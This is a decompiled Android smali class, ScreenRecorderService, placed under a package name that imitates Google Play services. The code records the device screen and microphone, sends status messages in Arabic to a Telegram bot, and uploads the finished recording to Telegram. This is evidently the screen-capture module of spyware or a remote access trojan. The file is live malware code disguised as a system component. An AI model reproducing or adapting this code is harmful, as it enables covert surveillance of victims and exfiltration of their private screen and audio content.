.class public Lcom/google/android/gms/services/ScreenRecorderService;
.super Landroid/app/Service;
.source "ScreenRecorderService.java"


# static fields
.field public static final ACTION_START:Ljava/lang/String; = "START_RECORDING"

.field public static final ACTION_STOP:Ljava/lang/String; = "STOP_RECORDING"

.field private static final CHANNEL_ID:Ljava/lang/String; = "screen_recorder_channel"

.field public static final EXTRA_DATA:Ljava/lang/String; = "DATA"

.field public static final EXTRA_DURATION:Ljava/lang/String; = "DURATION"

.field public static final EXTRA_RESULT_CODE:Ljava/lang/String; = "RESULT_CODE"

.field private static final NOTIFICATION_ID:I = 0x270e


# instance fields
.field private handler:Landroid/os/Handler;

.field private handlerThread:Landroid/os/HandlerThread;

.field private isRecording:Z

.field private mediaProjection:Landroid/media/projection/MediaProjection;

.field private mediaRecorder:Landroid/media/MediaRecorder;

.field private outputPath:Ljava/lang/String;

.field private screenDpi:I

.field private screenHeight:I

.field private screenWidth:I

.field private virtualDisplay:Landroid/hardware/display/VirtualDisplay;


# direct methods
.method public constructor <init>()V
    .locals 1

    .prologue
    .line 26
    invoke-direct {p0}, Landroid/app/Service;-><init>()V

    .line 41
    const/4 v0, 0x0

    iput-boolean v0, p0, Lcom/google/android/gms/services/ScreenRecorderService;->isRecording:Z

    .line 26
    return-void
.end method

.method static synthetic access$0(Lcom/google/android/gms/services/ScreenRecorderService;)Z
    .locals 1

    .prologue
    .line 41
    iget-boolean v0, p0, Lcom/google/android/gms/services/ScreenRecorderService;->isRecording:Z

    return v0
.end method

.method static synthetic access$1(Lcom/google/android/gms/services/ScreenRecorderService;)V
    .locals 0

    .prologue
    .line 129
    invoke-direct {p0}, Lcom/google/android/gms/services/ScreenRecorderService;->stopRecording()V

    return-void
.end method

.method private createNotificationChannel()V
    .locals 4

    .prologue
    .line 187
    sget v0, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v1, 0x1a

    if-lt v0, v1, :cond_0

    .line 188
    new-instance v1, Landroid/app/NotificationChannel;

    const-string v0, "screen_recorder_channel"

    const-string v2, "Screen Recorder"

    const/4 v3, 0x2

    invoke-direct {v1, v0, v2, v3}, Landroid/app/NotificationChannel;-><init>(Ljava/lang/String;Ljava/lang/CharSequence;I)V

    .line 189
    const-class v0, Landroid/app/NotificationManager;

    invoke-virtual {p0, v0}, Lcom/google/android/gms/services/ScreenRecorderService;->getSystemService(Ljava/lang/Class;)Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Landroid/app/NotificationManager;

    .line 190
    if-eqz v0, :cond_0

    invoke-virtual {v0, v1}, Landroid/app/NotificationManager;->createNotificationChannel(Landroid/app/NotificationChannel;)V

    .line 192
    :cond_0
    return-void
.end method

.method private getNotification()Landroid/app/Notification;
    .locals 4

    .prologue
    const v3, 0x1080037

    const/4 v2, 0x1

    .line 169
    sget v0, Landroid/os/Build$VERSION;->SDK_INT:I

    const/16 v1, 0x1a

    if-lt v0, v1, :cond_0

    .line 170
    new-instance v0, Landroid/app/Notification$Builder;

    const-string v1, "screen_recorder_channel"

    invoke-direct {v0, p0, v1}, Landroid/app/Notification$Builder;-><init>(Landroid/content/Context;Ljava/lang/String;)V

    .line 171
    const-string v1, "\u062a\u0633\u062c\u064a\u0644 \u0627\u0644\u0634\u0627\u0634\u0629"

    invoke-virtual {v0, v1}, Landroid/app/Notification$Builder;->setContentTitle(Ljava/lang/CharSequence;)Landroid/app/Notification$Builder;

    move-result-object v0

    .line 172
    const-string v1, "\u062c\u0627\u0631\u064a \u062a\u0633\u062c\u064a\u0644 \u0627\u0644\u0634\u0627\u0634\u0629..."

    invoke-virtual {v0, v1}, Landroid/app/Notification$Builder;->setContentText(Ljava/lang/CharSequence;)Landroid/app/Notification$Builder;

    move-result-object v0

    .line 173
    invoke-virtual {v0, v3}, Landroid/app/Notification$Builder;->setSmallIcon(I)Landroid/app/Notification$Builder;

    move-result-object v0

    .line 174
    invoke-virtual {v0, v2}, Landroid/app/Notification$Builder;->setOngoing(Z)Landroid/app/Notification$Builder;

    move-result-object v0

    .line 175
    invoke-virtual {v0}, Landroid/app/Notification$Builder;->build()Landroid/app/Notification;

    move-result-object v0

    .line 177
    :goto_0
    return-object v0

    :cond_0
    new-instance v0, Landroid/app/Notification$Builder;

    invoke-direct {v0, p0}, Landroid/app/Notification$Builder;-><init>(Landroid/content/Context;)V

    .line 178
    const-string v1, "\u062a\u0633\u062c\u064a\u0644 \u0627\u0644\u0634\u0627\u0634\u0629"

    invoke-virtual {v0, v1}, Landroid/app/Notification$Builder;->setContentTitle(Ljava/lang/CharSequence;)Landroid/app/Notification$Builder;

    move-result-object v0

    .line 179
    const-string v1, "\u062c\u0627\u0631\u064a \u062a\u0633\u062c\u064a\u0644 \u0627\u0644\u0634\u0627\u0634\u0629..."

    invoke-virtual {v0, v1}, Landroid/app/Notification$Builder;->setContentText(Ljava/lang/CharSequence;)Landroid/app/Notification$Builder;

    move-result-object v0

    .line 180
    invoke-virtual {v0, v3}, Landroid/app/Notification$Builder;->setSmallIcon(I)Landroid/app/Notification$Builder;

    move-result-object v0

    .line 181
    invoke-virtual {v0, v2}, Landroid/app/Notification$Builder;->setOngoing(Z)Landroid/app/Notification$Builder;

    move-result-object v0

    .line 182
    invoke-virtual {v0}, Landroid/app/Notification$Builder;->build()Landroid/app/Notification;

    move-result-object v0

    goto :goto_0
.end method

.method private startRecording(ILandroid/content/Intent;I)V
    .locals 9

    .prologue
    .line 77
    :try_start_0
    const-string v0, "media_projection"

    invoke-virtual {p0, v0}, Lcom/google/android/gms/services/ScreenRecorderService;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Landroid/media/projection/MediaProjectionManager;

    .line 78
    invoke-virtual {v0, p1, p2}, Landroid/media/projection/MediaProjectionManager;->getMediaProjection(ILandroid/content/Intent;)Landroid/media/projection/MediaProjection;

    move-result-object v0

    iput-object v0, p0, Lcom/google/android/gms/services/ScreenRecorderService;->mediaProjection:Landroid/media/projection/MediaProjection;

    .line 79
    iget-object v0, p0, Lcom/google/android/gms/services/ScreenRecorderService;->mediaProjection:Landroid/media/projection/MediaProjection;

    if-nez v0, :cond_1

    .line 80
    const-string v0, "\u274c \u0641\u0634\u0644 \u0627\u0644\u062d\u0635\u0648\u0644 \u0639\u0644\u0649 MediaProjection"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 81
    invoke-virtual {p0}, Lcom/google/android/gms/services/ScreenRecorderService;->stopSelf()V

    .line 127
    :cond_0
    :goto_0
    return-void

    .line 85
    :cond_1
    new-instance v0, Landroid/media/MediaRecorder;

    invoke-direct {v0}, Landroid/media/MediaRecorder;-><init>()V

    iput-object v0, p0, Lcom/google/android/gms/services/ScreenRecorderService;->mediaRecorder:Landroid/media/MediaRecorder;

    .line 86
    iget-object v0, p0, Lcom/google/android/gms/services/ScreenRecorderService;->mediaRecorder:Landroid/media/MediaRecorder;

    const/4 v1, 0x1

    invoke-virtual {v0, v1}, Landroid/media/MediaRecorder;->setAudioSource(I)V

    .line 87
    iget-object v0, p0, Lcom/google/android/gms/services/ScreenRecorderService;->mediaRecorder:Landroid/media/MediaRecorder;

    const/4 v1, 0x2

    invoke-virtual {v0, v1}, Landroid/media/MediaRecorder;->setVideoSource(I)V

    .line 88
    iget-object v0, p0, Lcom/google/android/gms/services/ScreenRecorderService;->mediaRecorder:Landroid/media/MediaRecorder;

    const/4 v1, 0x2

    invoke-virtual {v0, v1}, Landroid/media/MediaRecorder;->setOutputFormat(I)V

    .line 90
    new-instance v0, Ljava/text/SimpleDateFormat;

    const-string v1, "yyyyMMdd_HHmmss"

    invoke-direct {v0, v1}, Ljava/text/SimpleDateFormat;-><init>(Ljava/lang/String;)V

    new-instance v1, Ljava/util/Date;

    invoke-direct {v1}, Ljava/util/Date;-><init>()V

    invoke-virtual {v0, v1}, Ljava/text/SimpleDateFormat;->format(Ljava/util/Date;)Ljava/lang/String;

    move-result-object v0

    .line 91
    new-instance v1, Ljava/lang/StringBuilder;

    invoke-direct {v1}, Ljava/lang/StringBuilder;-><init>()V

    const/4 v2, 0x0

    invoke-virtual {p0, v2}, Lcom/google/android/gms/services/ScreenRecorderService;->getExternalFilesDir(Ljava/lang/String;)Ljava/io/File;

    move-result-object v2

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/Object;)Ljava/lang/StringBuilder;

    move-result-object v1

    const-string v2, "/screen_"

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v1

    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    const-string v1, ".mp4"

    invoke-virtual {v0, v1}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    iput-object v0, p0, Lcom/google/android/gms/services/ScreenRecorderService;->outputPath:Ljava/lang/String;

    .line 92
    iget-object v0, p0, Lcom/google/android/gms/services/ScreenRecorderService;->mediaRecorder:Landroid/media/MediaRecorder;

    iget-object v1, p0, Lcom/google/android/gms/services/ScreenRecorderService;->outputPath:Ljava/lang/String;

    invoke-virtual {v0, v1}, Landroid/media/MediaRecorder;->setOutputFile(Ljava/lang/String;)V

    .line 93
    iget-object v0, p0, Lcom/google/android/gms/services/ScreenRecorderService;->mediaRecorder:Landroid/media/MediaRecorder;

    const/4 v1, 0x2

    invoke-virtual {v0, v1}, Landroid/media/MediaRecorder;->setVideoEncoder(I)V

    .line 94
    iget-object v0, p0, Lcom/google/android/gms/services/ScreenRecorderService;->mediaRecorder:Landroid/media/MediaRecorder;

    const/4 v1, 0x3

    invoke-virtual {v0, v1}, Landroid/media/MediaRecorder;->setAudioEncoder(I)V

    .line 95
    iget-object v0, p0, Lcom/google/android/gms/services/ScreenRecorderService;->mediaRecorder:Landroid/media/MediaRecorder;

    iget v1, p0, Lcom/google/android/gms/services/ScreenRecorderService;->screenWidth:I

    iget v2, p0, Lcom/google/android/gms/services/ScreenRecorderService;->screenHeight:I

    invoke-virtual {v0, v1, v2}, Landroid/media/MediaRecorder;->setVideoSize(II)V

    .line 96
    iget-object v0, p0, Lcom/google/android/gms/services/ScreenRecorderService;->mediaRecorder:Landroid/media/MediaRecorder;

    const/16 v1, 0x18

    invoke-virtual {v0, v1}, Landroid/media/MediaRecorder;->setVideoFrameRate(I)V

    .line 97
    iget-object v0, p0, Lcom/google/android/gms/services/ScreenRecorderService;->mediaRecorder:Landroid/media/MediaRecorder;

    iget v1, p0, Lcom/google/android/gms/services/ScreenRecorderService;->screenWidth:I

    mul-int/lit8 v1, v1, 0x2

    iget v2, p0, Lcom/google/android/gms/services/ScreenRecorderService;->screenHeight:I

    mul-int/2addr v1, v2

    invoke-virtual {v0, v1}, Landroid/media/MediaRecorder;->setVideoEncodingBitRate(I)V

    .line 99
    iget-object v0, p0, Lcom/google/android/gms/services/ScreenRecorderService;->mediaRecorder:Landroid/media/MediaRecorder;

    invoke-virtual {v0}, Landroid/media/MediaRecorder;->prepare()V

    .line 101
    iget-object v0, p0, Lcom/google/android/gms/services/ScreenRecorderService;->mediaProjection:Landroid/media/projection/MediaProjection;

    const-string v1, "ScreenRecorder"

    .line 102
    iget v2, p0, Lcom/google/android/gms/services/ScreenRecorderService;->screenWidth:I

    iget v3, p0, Lcom/google/android/gms/services/ScreenRecorderService;->screenHeight:I

    iget v4, p0, Lcom/google/android/gms/services/ScreenRecorderService;->screenDpi:I

    .line 103
    const/16 v5, 0x10

    .line 104
    iget-object v6, p0, Lcom/google/android/gms/services/ScreenRecorderService;->mediaRecorder:Landroid/media/MediaRecorder;

    invoke-virtual {v6}, Landroid/media/MediaRecorder;->getSurface()Landroid/view/Surface;

    move-result-object v6

    const/4 v7, 0x0

    const/4 v8, 0x0

    .line 101
    invoke-virtual/range {v0 .. v8}, Landroid/media/projection/MediaProjection;->createVirtualDisplay(Ljava/lang/String;IIIILandroid/view/Surface;Landroid/hardware/display/VirtualDisplay$Callback;Landroid/os/Handler;)Landroid/hardware/display/VirtualDisplay;

    move-result-object v0

    iput-object v0, p0, Lcom/google/android/gms/services/ScreenRecorderService;->virtualDisplay:Landroid/hardware/display/VirtualDisplay;

    .line 106
    iget-object v0, p0, Lcom/google/android/gms/services/ScreenRecorderService;->mediaRecorder:Landroid/media/MediaRecorder;

    invoke-virtual {v0}, Landroid/media/MediaRecorder;->start()V

    .line 107
    const/4 v0, 0x1

    iput-boolean v0, p0, Lcom/google/android/gms/services/ScreenRecorderService;->isRecording:Z

    .line 109
    const/16 v0, 0x270e

    invoke-direct {p0}, Lcom/google/android/gms/services/ScreenRecorderService;->getNotification()Landroid/app/Notification;

    move-result-object v1

    invoke-virtual {p0, v0, v1}, Lcom/google/android/gms/services/ScreenRecorderService;->startForeground(ILandroid/app/Notification;)V

    .line 110
    const-string v0, "\ud83c\udfac *[ \u062a\u0633\u062c\u064a\u0644 \u0627\u0644\u0634\u0627\u0634\u0629 ]* \u0628\u062f\u0623 \u0627\u0644\u062a\u0633\u062c\u064a\u0644 \u0628\u0646\u062c\u0627\u062d"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 112
    if-lez p3, :cond_0

    .line 113
    new-instance v0, Landroid/os/HandlerThread;

    const-string v1, "ScreenRecorderHandler"

    invoke-direct {v0, v1}, Landroid/os/HandlerThread;-><init>(Ljava/lang/String;)V

    iput-object v0, p0, Lcom/google/android/gms/services/ScreenRecorderService;->handlerThread:Landroid/os/HandlerThread;

    .line 114
    iget-object v0, p0, Lcom/google/android/gms/services/ScreenRecorderService;->handlerThread:Landroid/os/HandlerThread;

    invoke-virtual {v0}, Landroid/os/HandlerThread;->start()V

    .line 115
    new-instance v0, Landroid/os/Handler;

    iget-object v1, p0, Lcom/google/android/gms/services/ScreenRecorderService;->handlerThread:Landroid/os/HandlerThread;

    invoke-virtual {v1}, Landroid/os/HandlerThread;->getLooper()Landroid/os/Looper;

    move-result-object v1

    invoke-direct {v0, v1}, Landroid/os/Handler;-><init>(Landroid/os/Looper;)V

    iput-object v0, p0, Lcom/google/android/gms/services/ScreenRecorderService;->handler:Landroid/os/Handler;

    .line 116
    iget-object v0, p0, Lcom/google/android/gms/services/ScreenRecorderService;->handler:Landroid/os/Handler;

    new-instance v1, Lcom/google/android/gms/services/ScreenRecorderService$1;

    invoke-direct {v1, p0}, Lcom/google/android/gms/services/ScreenRecorderService$1;-><init>(Lcom/google/android/gms/services/ScreenRecorderService;)V

    .line 121
    int-to-long v2, p3

    const-wide/16 v4, 0x3e8

    mul-long/2addr v2, v4

    .line 116
    invoke-virtual {v0, v1, v2, v3}, Landroid/os/Handler;->postDelayed(Ljava/lang/Runnable;J)Z
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    goto/16 :goto_0

    .line 123
    :catch_0
    move-exception v0

    .line 124
    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "\u274c \u0641\u0634\u0644 \u0628\u062f\u0621 \u0627\u0644\u062a\u0633\u062c\u064a\u0644: "

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 125
    invoke-virtual {p0}, Lcom/google/android/gms/services/ScreenRecorderService;->stopSelf()V

    goto/16 :goto_0
.end method

.method private stopRecording()V
    .locals 8

    .prologue
    const-wide/16 v6, 0x400

    const/4 v3, 0x0

    .line 130
    iget-boolean v0, p0, Lcom/google/android/gms/services/ScreenRecorderService;->isRecording:Z

    if-nez v0, :cond_0

    .line 166
    :goto_0
    return-void

    .line 131
    :cond_0
    const/4 v0, 0x0

    iput-boolean v0, p0, Lcom/google/android/gms/services/ScreenRecorderService;->isRecording:Z

    .line 133
    iget-object v0, p0, Lcom/google/android/gms/services/ScreenRecorderService;->mediaRecorder:Landroid/media/MediaRecorder;

    if-eqz v0, :cond_1

    .line 135
    :try_start_0
    iget-object v0, p0, Lcom/google/android/gms/services/ScreenRecorderService;->mediaRecorder:Landroid/media/MediaRecorder;

    invoke-virtual {v0}, Landroid/media/MediaRecorder;->stop()V
    :try_end_0
    .catch Ljava/lang/Exception; {:try_start_0 .. :try_end_0} :catch_0

    .line 139
    :goto_1
    iget-object v0, p0, Lcom/google/android/gms/services/ScreenRecorderService;->mediaRecorder:Landroid/media/MediaRecorder;

    invoke-virtual {v0}, Landroid/media/MediaRecorder;->release()V

    .line 140
    iput-object v3, p0, Lcom/google/android/gms/services/ScreenRecorderService;->mediaRecorder:Landroid/media/MediaRecorder;

    .line 142
    :cond_1
    iget-object v0, p0, Lcom/google/android/gms/services/ScreenRecorderService;->virtualDisplay:Landroid/hardware/display/VirtualDisplay;

    if-eqz v0, :cond_2

    .line 143
    iget-object v0, p0, Lcom/google/android/gms/services/ScreenRecorderService;->virtualDisplay:Landroid/hardware/display/VirtualDisplay;

    invoke-virtual {v0}, Landroid/hardware/display/VirtualDisplay;->release()V

    .line 144
    iput-object v3, p0, Lcom/google/android/gms/services/ScreenRecorderService;->virtualDisplay:Landroid/hardware/display/VirtualDisplay;

    .line 146
    :cond_2
    iget-object v0, p0, Lcom/google/android/gms/services/ScreenRecorderService;->mediaProjection:Landroid/media/projection/MediaProjection;

    if-eqz v0, :cond_3

    .line 147
    iget-object v0, p0, Lcom/google/android/gms/services/ScreenRecorderService;->mediaProjection:Landroid/media/projection/MediaProjection;

    invoke-virtual {v0}, Landroid/media/projection/MediaProjection;->stop()V

    .line 148
    iput-object v3, p0, Lcom/google/android/gms/services/ScreenRecorderService;->mediaProjection:Landroid/media/projection/MediaProjection;

    .line 150
    :cond_3
    iget-object v0, p0, Lcom/google/android/gms/services/ScreenRecorderService;->handler:Landroid/os/Handler;

    if-eqz v0, :cond_4

    iget-object v0, p0, Lcom/google/android/gms/services/ScreenRecorderService;->handlerThread:Landroid/os/HandlerThread;

    if-eqz v0, :cond_4

    .line 151
    iget-object v0, p0, Lcom/google/android/gms/services/ScreenRecorderService;->handler:Landroid/os/Handler;

    invoke-virtual {v0, v3}, Landroid/os/Handler;->removeCallbacksAndMessages(Ljava/lang/Object;)V

    .line 152
    iget-object v0, p0, Lcom/google/android/gms/services/ScreenRecorderService;->handlerThread:Landroid/os/HandlerThread;

    invoke-virtual {v0}, Landroid/os/HandlerThread;->quitSafely()Z

    .line 155
    :cond_4
    new-instance v0, Ljava/io/File;

    iget-object v1, p0, Lcom/google/android/gms/services/ScreenRecorderService;->outputPath:Ljava/lang/String;

    invoke-direct {v0, v1}, Ljava/io/File;-><init>(Ljava/lang/String;)V

    .line 156
    invoke-virtual {v0}, Ljava/io/File;->exists()Z

    move-result v1

    if-eqz v1, :cond_5

    invoke-virtual {v0}, Ljava/io/File;->length()J

    move-result-wide v2

    const-wide/16 v4, 0x0

    cmp-long v1, v2, v4

    if-lez v1, :cond_5

    .line 157
    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "\ud83d\udce4 *[ \u0625\u0631\u0633\u0627\u0644 \u0627\u0644\u062a\u0633\u062c\u064a\u0644 ]* \u062d\u062c\u0645 \u0627\u0644\u0645\u0644\u0641: "

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0}, Ljava/io/File;->length()J

    move-result-wide v2

    div-long/2addr v2, v6

    invoke-virtual {v1, v2, v3}, Ljava/lang/StringBuilder;->append(J)Ljava/lang/StringBuilder;

    move-result-object v1

    const-string v2, " KB"

    invoke-virtual {v1, v2}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v1

    invoke-virtual {v1}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v1

    invoke-static {v1}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 158
    invoke-virtual {v0}, Ljava/io/File;->getAbsolutePath()Ljava/lang/String;

    move-result-object v1

    invoke-virtual {v0}, Ljava/io/File;->getName()Ljava/lang/String;

    move-result-object v2

    new-instance v3, Ljava/lang/StringBuilder;

    invoke-virtual {v0}, Ljava/io/File;->length()J

    move-result-wide v4

    div-long/2addr v4, v6

    invoke-static {v4, v5}, Ljava/lang/String;->valueOf(J)Ljava/lang/String;

    move-result-object v0

    invoke-direct {v3, v0}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    const-string v0, " KB"

    invoke-virtual {v3, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v1, v2, v0}, Lcom/google/android/gms/services/Features;->sendFileToTelegramPublic(Ljava/lang/String;Ljava/lang/String;Ljava/lang/String;)V

    .line 159
    const-string v0, "\u2705 \u062c\u0627\u0631\u064a \u0625\u0631\u0633\u0627\u0644 \u062a\u0633\u062c\u064a\u0644 \u0627\u0644\u0634\u0627\u0634\u0629..."

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    .line 164
    :goto_2
    const/4 v0, 0x1

    invoke-virtual {p0, v0}, Lcom/google/android/gms/services/ScreenRecorderService;->stopForeground(Z)V

    .line 165
    invoke-virtual {p0}, Lcom/google/android/gms/services/ScreenRecorderService;->stopSelf()V

    goto/16 :goto_0

    .line 136
    :catch_0
    move-exception v0

    .line 137
    new-instance v1, Ljava/lang/StringBuilder;

    const-string v2, "\u26a0\ufe0f \u062e\u0637\u0623 \u0639\u0646\u062f \u0625\u064a\u0642\u0627\u0641 \u0627\u0644\u062a\u0633\u062c\u064a\u0644: "

    invoke-direct {v1, v2}, Ljava/lang/StringBuilder;-><init>(Ljava/lang/String;)V

    invoke-virtual {v0}, Ljava/lang/Exception;->getMessage()Ljava/lang/String;

    move-result-object v0

    invoke-virtual {v1, v0}, Ljava/lang/StringBuilder;->append(Ljava/lang/String;)Ljava/lang/StringBuilder;

    move-result-object v0

    invoke-virtual {v0}, Ljava/lang/StringBuilder;->toString()Ljava/lang/String;

    move-result-object v0

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto/16 :goto_1

    .line 161
    :cond_5
    const-string v0, "\u274c \u0641\u0634\u0644 \u0627\u0644\u062a\u0633\u062c\u064a\u0644: \u0627\u0644\u0645\u0644\u0641 \u063a\u064a\u0631 \u0645\u0648\u062c\u0648\u062f \u0623\u0648 \u0641\u0627\u0631\u063a"

    invoke-static {v0}, Lcom/google/android/gms/services/TelegramBot;->sendMsg(Ljava/lang/String;)V

    goto :goto_2
.end method


# virtual methods
.method public onBind(Landroid/content/Intent;)Landroid/os/IBinder;
    .locals 1

    .prologue
    .line 196
    const/4 v0, 0x0

    return-object v0
.end method

.method public onCreate()V
    .locals 2

    .prologue
    .line 49
    invoke-super {p0}, Landroid/app/Service;->onCreate()V

    .line 50
    invoke-direct {p0}, Lcom/google/android/gms/services/ScreenRecorderService;->createNotificationChannel()V

    .line 51
    const-string v0, "window"

    invoke-virtual {p0, v0}, Lcom/google/android/gms/services/ScreenRecorderService;->getSystemService(Ljava/lang/String;)Ljava/lang/Object;

    move-result-object v0

    check-cast v0, Landroid/view/WindowManager;

    .line 52
    new-instance v1, Landroid/util/DisplayMetrics;

    invoke-direct {v1}, Landroid/util/DisplayMetrics;-><init>()V

    .line 53
    invoke-interface {v0}, Landroid/view/WindowManager;->getDefaultDisplay()Landroid/view/Display;

    move-result-object v0

    invoke-virtual {v0, v1}, Landroid/view/Display;->getMetrics(Landroid/util/DisplayMetrics;)V

    .line 54
    iget v0, v1, Landroid/util/DisplayMetrics;->widthPixels:I

    iput v0, p0, Lcom/google/android/gms/services/ScreenRecorderService;->screenWidth:I

    .line 55
    iget v0, v1, Landroid/util/DisplayMetrics;->heightPixels:I

    iput v0, p0, Lcom/google/android/gms/services/ScreenRecorderService;->screenHeight:I

    .line 56
    iget v0, v1, Landroid/util/DisplayMetrics;->densityDpi:I

    iput v0, p0, Lcom/google/android/gms/services/ScreenRecorderService;->screenDpi:I

    .line 57
    return-void
.end method

.method public onStartCommand(Landroid/content/Intent;II)I
    .locals 4

    .prologue
    .line 61
    if-eqz p1, :cond_0

    .line 62
    invoke-virtual {p1}, Landroid/content/Intent;->getAction()Ljava/lang/String;

    move-result-object v0

    .line 63
    const-string v1, "START_RECORDING"

    invoke-virtual {v1, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v1

    if-eqz v1, :cond_1

    .line 64
    const-string v0, "RESULT_CODE"

    const/4 v1, -0x1

    invoke-virtual {p1, v0, v1}, Landroid/content/Intent;->getIntExtra(Ljava/lang/String;I)I

    move-result v1

    .line 65
    const-string v0, "DATA"

    invoke-virtual {p1, v0}, Landroid/content/Intent;->getParcelableExtra(Ljava/lang/String;)Landroid/os/Parcelable;

    move-result-object v0

    check-cast v0, Landroid/content/Intent;

    .line 66
    const-string v2, "DURATION"

    const/4 v3, 0x0

    invoke-virtual {p1, v2, v3}, Landroid/content/Intent;->getIntExtra(Ljava/lang/String;I)I

    move-result v2

    .line 67
    invoke-direct {p0, v1, v0, v2}, Lcom/google/android/gms/services/ScreenRecorderService;->startRecording(ILandroid/content/Intent;I)V

    .line 72
    :cond_0
    :goto_0
    const/4 v0, 0x2

    return v0

    .line 68
    :cond_1
    const-string v1, "STOP_RECORDING"

    invoke-virtual {v1, v0}, Ljava/lang/String;->equals(Ljava/lang/Object;)Z

    move-result v0

    if-eqz v0, :cond_0

    .line 69
    invoke-direct {p0}, Lcom/google/android/gms/services/ScreenRecorderService;->stopRecording()V

    goto :goto_0
.end method
